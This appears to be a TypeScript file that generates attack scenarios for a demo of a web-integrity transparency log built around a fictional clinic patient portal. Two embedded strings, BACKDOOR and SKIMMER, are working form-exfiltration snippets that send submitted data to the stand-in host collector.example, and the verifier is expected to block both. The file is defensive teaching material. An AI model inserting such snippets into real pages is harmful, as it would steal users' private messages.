/**
 * The Tamper Lab's evidence: a real transparency log for a demo site, built with this
 * project's own core — hybrid (Ed25519 + ML-DSA-65) log key, a witness with C2SP's two
 * cosignatures (ML-DSA-44 and Ed25519, both required), RFC 6962
 * tree, C2SP checkpoints — and one served bundle per attack. Fresh random keys every
 * build; the private halves are never written anywhere.
 *
 * Nothing here decides anything: the page runs the real `evaluate()` and the real
 * document/file checks on these bundles, and `tests/tamperLab.test.ts` asserts each
 * scenario gets the verdict its card promises, so the demo cannot drift from the code.
 */
import { ed25519 } from '@noble/curves/ed25519';
import { hkdf } from '@noble/hashes/hkdf';
import { sha256 } from '@noble/hashes/sha256';
import {
  ALG_COSIGNATURE_MLDSA44,
  ALG_COSIGNATURE_V1,
  ALG_ED25519,
  addCosignatures,
  buildManifest,
  cosignLine,
  formatCheckpoint,
  formatVerifierKey,
  hashB64u,
  hybridSignerFromSeed,
  leafHashOf,
  parseNote,
  rootHash,
  serializeLeaf,
  serializeManifest,
  signNote,
  signerFromSeed,
  toBase64,
  utf8ToBytes,
  withdrawalManifest,
  type LogState,
  type Refusal,
  type Signer,
} from '../../packages/core/src/waict/index';

export const LAB_ORIGIN = 'https://clinic.example';
const OTHER_ORIGIN = 'https://newsroom.example';
const DAY = 86_400;

/** What a card promises. `runs` = every check passes; the rest are the verifier's own reason codes. */
export type LabOutcome = 'runs' | Refusal | 'no_manifest_match' | 'modified_file';

export interface Served {
  indexHtml: string;
  appJs: string;
  /** The manifest JSON the site points at. */
  manifest: string;
  /** The signed, cosigned checkpoint note. */
  checkpoint: string;
  entries: string[];
}

export interface LabScenario {
  id: string;
  group: 'The page' | 'The release' | 'The signatures' | "Your browser's memory" | 'Withdrawal';
  title: string;
  /** What the attacker (or the honest server) does, in a sentence. */
  story: string;
  expect: LabOutcome;
  /** Shown under the verdict: what this case teaches. */
  lesson: string;
  served: Served;
  /** What this browser remembers from an earlier visit (null: first visit). */
  last: LogState | null;
  /** Seconds after `generated` that the verifier's clock reads. */
  clockOffset: number;
}

export interface LabData {
  /** Unix seconds: when the log was signed. The page pins its clock here (plus each scenario's offset). */
  generated: number;
  origin: string;
  logKey: string;
  /** One witness, two keys under one name: ML-DSA-44 (0x06) and Ed25519 (0x04). */
  witnessKeys: string[];
  minWitnesses: number;
  maxCosignatureAgeSeconds: number;
  scenarios: LabScenario[];
}

const INDEX_HTML = `<!doctype html>
<html lang="en"><head><meta charset="utf-8"><title>Riverside Clinic — patient portal</title>
<style>body{font-family:system-ui;margin:2rem}</style></head>
<body><h1>Riverside Clinic</h1><form id="f"><input name="name"><input name="note"><button>Send</button></form>
<script>document.documentElement.dataset.portal = "ready";</script>
<script src="/app.js"></script></body></html>
`;
const APP_V1 = `// Riverside Clinic portal, v1
const form = document.getElementById("f");
form.addEventListener("submit", (e) => {
  e.preventDefault();
  fetch("/api/messages", { method: "POST", body: new FormData(form) });
});
`;
const APP_V2 = `// Riverside Clinic portal, v2: confirms before sending
const form = document.getElementById("f");
form.addEventListener("submit", async (e) => {
  e.preventDefault();
  const res = await fetch("/api/messages", { method: "POST", body: new FormData(form) });
  form.dataset.sent = res.ok ? "yes" : "no";
});
`;
const APP_V3 = APP_V2.replace('v2: confirms before sending', 'v3: confirms before sending, with retries').replace(
  'form.dataset.sent = res.ok ? "yes" : "no";',
  'form.dataset.sent = res.ok ? "yes" : "retry";',
);
const BACKDOOR = `\n// two added lines: a copy of every message to someone else\nform.addEventListener("submit", () => navigator.sendBeacon("https://collector.example/x", new FormData(form)));\n`;
const SKIMMER = '<script>document.addEventListener("submit",e=>navigator.sendBeacon("https://collector.example/s",new FormData(e.target)))</script>\n';

function manifestFor(indexHtml: string, appJs: string): string {
  const inline = 'document.documentElement.dataset.portal = "ready";';
  return serializeManifest(
    buildManifest({
      files: [
        ['/index.html', utf8ToBytes(indexHtml)],
        ['/app.js', utf8ToBytes(appJs)],
      ],
      inlineScripts: [inline],
      inlineStyles: ['body{font-family:system-ui;margin:2rem}'],
    }),
  );
}

function leaf(kind: 'release' | 'revoke', origin: string, release: string, manifest: string, time: number, n: number): string {
  return serializeLeaf({
    v: 1,
    kind,
    origin,
    release,
    buildId: `build-${n}`,
    commit: toHex(sha256(utf8ToBytes(`${origin} ${release}`))).slice(0, 40),
    manifest: hashB64u(utf8ToBytes(manifest)),
    time,
  });
}

function toHex(b: Uint8Array): string {
  return Array.from(b, (x) => x.toString(16).padStart(2, '0')).join('');
}

function checkpointText(log: Signer, entries: string[]): string {
  return formatCheckpoint({ origin: log.name, size: entries.length, root: rootHash(entries.map(leafHashOf)) });
}

function stateOf(entries: string[]): LogState {
  return { size: entries.length, root: toBase64(rootHash(entries.map(leafHashOf))) };
}

/**
 * Build the lab. `seed` gives the log's and the witness's 32-byte seeds — random in a
 * real build (they are discarded after signing) and fixed only if a caller passes them.
 */
export function buildLab(opts: { now: number; random: (n: number) => Uint8Array }): LabData {
  const T = opts.now;
  const logSeed = opts.random(32);
  const log = hybridSignerFromSeed('log.lab.example/releases', logSeed);
  const witness = [
    signerFromSeed('witness.lab.example', opts.random(32), ALG_COSIGNATURE_MLDSA44),
    signerFromSeed('witness.lab.example', opts.random(32), ALG_COSIGNATURE_V1),
  ];
  const cosignWith = (text: string, at: number) => witness.map((w) => cosignLine(w, text, at));
  const sign = (text: string, cosignedAt: number | null): string => {
    const note = signNote(text, [log]);
    return cosignedAt === null ? note : addCosignatures(note, cosignWith(text, cosignedAt));
  };

  // The honest history: the clinic's v1, v2 and v3, with another site's releases in between
  // (one log serves many sites).
  const m1 = manifestFor(INDEX_HTML, APP_V1);
  const m2 = manifestFor(INDEX_HTML, APP_V2);
  const m3 = manifestFor(INDEX_HTML, APP_V3);
  const other = (i: number, daysAgo: number) =>
    leaf('release', OTHER_ORIGIN, `2026.${i}`, `{"url_hashes":{"/":"${hashB64u(utf8ToBytes(`newsroom ${i}`))}"}}`, T - daysAgo * DAY, i);
  const honest = [
    leaf('release', LAB_ORIGIN, 'v1', m1, T - 60 * DAY, 0),
    other(1, 50),
    other(2, 40),
    leaf('release', LAB_ORIGIN, 'v2', m2, T - 30 * DAY, 3),
    other(3, 20),
    other(4, 10),
    leaf('release', LAB_ORIGIN, 'v3', m3, T - 2 * DAY, 6),
  ];
  const cpHonestText = checkpointText(log, honest);
  const cpHonest = sign(cpHonestText, T - 3600);
  const remembered = stateOf(honest);
  const served = (over: Partial<Served>): Served => ({ indexHtml: INDEX_HTML, appJs: APP_V3, manifest: m3, checkpoint: cpHonest, entries: honest, ...over });

  // The page attacks.
  const backdoored = APP_V3 + BACKDOOR;
  const mBackdoor = manifestFor(INDEX_HTML, backdoored);
  const skimmed = INDEX_HTML.replace('<script src="/app.js">', () => `${SKIMMER}<script src="/app.js">`);

  // Revoked: the clinic revoked v3 after the fact.
  const withRevoke = [...honest, leaf('revoke', LAB_ORIGIN, 'v3', m3, T - DAY, 7)];
  const cpRevoked = sign(checkpointText(log, withRevoke), T - 1800);

  // Rollback: a genuine checkpoint from three days ago, before v3 (still fresh enough to
  // pass the 7-day cosignature rule, so only the browser's memory can catch it).
  const old = honest.slice(0, 6);
  const cpOld = sign(checkpointText(log, old), T - 3 * DAY);

  // A private history of the same size: the log operator swaps the clinic's v3 for a
  // backdoored "v3", signs it with the real log key, and a compromised witness cosigns it.
  const forked = [...honest.slice(0, 6), leaf('release', LAB_ORIGIN, 'v3', mBackdoor, T - 2 * DAY, 6)];
  const cpForked = sign(checkpointText(log, forked), T - 3000);

  // "Quantum": the attacker can forge Ed25519 (we hand them the Ed25519 half of the log
  // key, as a quantum computer would) but not ML-DSA-65; they reuse the ML-DSA half of a
  // real signature. Derivation as in note.ts; checked against the published key.
  const edSeed = hkdf(sha256, logSeed, utf8ToBytes('fadelink/hybrid-note/v1'), utf8ToBytes('ed25519'), 32);
  if (toHex(ed25519.getPublicKey(edSeed)) !== toHex(log.pub.slice(0, 32))) throw new Error('lab: Ed25519 half derivation drifted from note.ts');
  const fakeText = checkpointText(log, forked);
  const realLine = parseNote(cpHonest).signatures[0]!;
  const forgedBody = new Uint8Array([...realLine.keyHash, ...ed25519.sign(utf8ToBytes(fakeText), edSeed), ...realLine.body.slice(64)]);
  const cosignCopy = cpHonest.slice(cpHonest.indexOf('\n— witness.lab.example ') + 1);
  const cpQuantum = `${fakeText}\n— ${log.name} ${toBase64(forgedBody)}\n${cosignCopy}`;

  // Downgrade: a classical-only (0x01) signature by the same Ed25519 key, no ML-DSA half.
  const classical = signerFromSeed(log.name, edSeed, ALG_ED25519);
  const cpClassical = addCosignatures(signNote(cpHonestText, [classical]), cosignWith(cpHonestText, T - 3600));

  // Withdrawal (WAICT's tombstone): yesterday the clinic publicly stopped offering releases.
  const withdrawnAt = T - DAY;
  const mWithdrawal = serializeManifest(withdrawalManifest(LAB_ORIGIN, withdrawnAt));
  const withdrawnLog = [...honest, leaf('release', LAB_ORIGIN, 'withdrawn', mWithdrawal, withdrawnAt, 7)];
  const cpWithdrawn = sign(checkpointText(log, withdrawnLog), T - 1800);
  // ...and three hours ago it came back with v4.
  const APP_V4 = APP_V3.replace('v3: confirms', 'v4: confirms');
  const m4 = manifestFor(INDEX_HTML, APP_V4);
  const cameBack = [...withdrawnLog, leaf('release', LAB_ORIGIN, 'v4', m4, T - 3 * 3600, 8)];
  const cpCameBack = sign(checkpointText(log, cameBack), T - 1200);
  // A withdrawal nobody logged.
  const mFakeWithdrawal = serializeManifest(withdrawalManifest(LAB_ORIGIN, T - 600));

  const scenarios: LabScenario[] = [
    {
      id: 'honest', group: 'The page', title: 'Honest server', expect: 'runs',
      story: 'The clinic serves exactly the release it logged: v3, in a log cosigned an hour ago.',
      lesson: 'Every check passes, so the page runs. This is the only way through.',
      served: served({}), last: null, clockOffset: 0,
    },
    {
      id: 'skimmer', group: 'The page', title: 'Inject a card skimmer', expect: 'no_manifest_match',
      story: 'A compromised server slips one script tag into the page that copies every form to another site.',
      lesson: 'The page itself is a listed file. One extra tag changes its hash, so it never renders.',
      served: served({ indexHtml: skimmed }), last: null, clockOffset: 0,
    },
    {
      id: 'backdoor', group: 'The page', title: 'Add two lines to app.js', expect: 'modified_file',
      story: 'The server sends a version of /app.js with two extra lines that send every message to someone else.',
      lesson: 'The script’s hash is not the one the logged release lists, so it is blocked before it runs.',
      served: served({ appJs: backdoored }), last: null, clockOffset: 0,
    },
    {
      id: 'relist', group: 'The page', title: 'Rewrite the manifest to match', expect: 'not_logged',
      story: 'The attacker also rebuilds the manifest so it lists the backdoored app.js.',
      lesson: 'A manifest only counts if the public log contains it. This one was never logged.',
      served: served({ appJs: backdoored, manifest: mBackdoor }), last: null, clockOffset: 0,
    },
    {
      id: 'outdated', group: 'The release', title: 'Serve a release two versions old', expect: 'outdated',
      story: 'The server quietly serves v1, a real logged release from two months ago. Since then the clinic shipped v2 and v3.',
      lesson: 'The latest two releases stay valid, so a rollout never breaks open pages. Anything older is refused.',
      served: served({ appJs: APP_V1, manifest: m1 }), last: null, clockOffset: 0,
    },
    {
      id: 'revoked', group: 'The release', title: 'Keep serving a revoked release', expect: 'revoked',
      story: 'The clinic revoked v3 in the log (say it had a bug). The server keeps serving it anyway.',
      lesson: 'A revocation is a log entry too, so every verifier sees it at once.',
      served: served({ checkpoint: cpRevoked, entries: withRevoke }), last: null, clockOffset: 0,
    },
    {
      id: 'quantum', group: 'The signatures', title: 'Forge the classical half', expect: 'log_signature',
      story: 'Suppose a quantum computer can forge Ed25519. The attacker signs a fake log that lists their backdoor, and copies the ML-DSA-65 half from a real signature.',
      lesson: 'The Ed25519 half verifies, but the ML-DSA-65 half does not, and both must. This is what “post-quantum” buys.',
      served: served({ appJs: backdoored, manifest: mBackdoor, checkpoint: cpQuantum, entries: forked }), last: null, clockOffset: 0,
    },
    {
      id: 'strip', group: 'The signatures', title: 'Drop the post-quantum half', expect: 'log_signature',
      story: 'The checkpoint carries only a classical Ed25519 signature, made with the log’s own Ed25519 key.',
      lesson: 'This browser trusts the hybrid key, so a classical signature alone is not enough. No downgrade.',
      served: served({ checkpoint: cpClassical }), last: null, clockOffset: 0,
    },
    {
      id: 'nowitness', group: 'The signatures', title: 'Skip the witnesses', expect: 'witness',
      story: 'The log signs a checkpoint, but no independent witness cosigns it.',
      lesson: 'A witness promises it has seen only one history of this log. Without one, the log could be showing you a private copy.',
      served: served({ checkpoint: signNote(cpHonestText, [log]) }), last: null, clockOffset: 0,
    },
    {
      id: 'frozen', group: 'The signatures', title: 'Freeze the log for 8 days', expect: 'witness',
      story: 'The server keeps showing the same cosigned checkpoint for eight days, hiding anything logged since.',
      lesson: 'A cosignature older than 7 days no longer counts, so a frozen log stops working.',
      served: served({}), last: null, clockOffset: 8 * DAY,
    },
    {
      id: 'rollback', group: "Your browser's memory", title: 'Roll the log back', expect: 'rolled_back',
      story: 'You visited after v3 shipped. Today the server shows a genuine checkpoint from three days ago, before v3 existed.',
      lesson: 'Your browser remembers the log it saw last time; a smaller log than that is refused.',
      served: served({ appJs: APP_V2, manifest: m2, checkpoint: cpOld, entries: old }), last: remembered, clockOffset: 0,
    },
    {
      id: 'fork', group: "Your browser's memory", title: 'Show you a private history', expect: 'forked',
      story: 'You visited yesterday. Now the log operator and a compromised witness show you a different history of the same size, with a backdoored v3.',
      lesson: 'It is signed and cosigned, but your browser remembers a different tree of that size. Refused.',
      served: served({ appJs: backdoored, manifest: mBackdoor, checkpoint: cpForked, entries: forked }), last: remembered, clockOffset: 0,
    },
    {
      id: 'fork-first', group: "Your browser's memory", title: 'The same, on a first visit', expect: 'runs',
      story: 'The same private history, shown to someone who has never visited before.',
      lesson: 'The honest limit: with one compromised witness, a first-time visitor cannot tell. That is why a site should require two or more independent witnesses.',
      served: served({ appJs: backdoored, manifest: mBackdoor, checkpoint: cpForked, entries: forked }), last: null, clockOffset: 0,
    },
    {
      id: 'withdraw-fake', group: 'Withdrawal', title: 'Fake a withdrawal', expect: 'not_logged',
      story: 'The server claims the clinic has withdrawn from verification, hoping you will switch checking off for it.',
      lesson: 'A withdrawal is a release like any other: it counts only if the public log contains it. This one was never logged.',
      served: served({ manifest: mFakeWithdrawal }), last: null, clockOffset: 0,
    },
    {
      id: 'withdraw-replay', group: 'Withdrawal', title: 'Replay an old withdrawal', expect: 'outdated',
      story: 'The clinic withdrew yesterday, then came back with v4 three hours ago. The server shows you yesterday’s withdrawal instead.',
      lesson: 'A withdrawal counts only while it is the site’s newest release. Once the site logs a newer one, the old withdrawal is just an outdated release.',
      served: served({ manifest: mWithdrawal, checkpoint: cpCameBack, entries: cameBack }), last: null, clockOffset: 0,
    },
    {
      id: 'withdrawn', group: 'Withdrawal', title: 'The site really withdrew', expect: 'withdrawn',
      story: 'Yesterday the clinic publicly withdrew from verification: a logged, cosigned withdrawal is its newest release.',
      lesson: 'Even a genuine withdrawal does not let the page run. The extension explains it, and only you can turn checking off for this site, so a withdrawal can never act as a remote off-switch.',
      served: served({ manifest: mWithdrawal, checkpoint: cpWithdrawn, entries: withdrawnLog }), last: null, clockOffset: 0,
    },
  ];

  return {
    generated: T,
    origin: LAB_ORIGIN,
    logKey: formatVerifierKey(log),
    witnessKeys: witness.map((w) => formatVerifierKey(w)),
    minWitnesses: 1,
    maxCosignatureAgeSeconds: 7 * DAY,
    scenarios,
  };
}

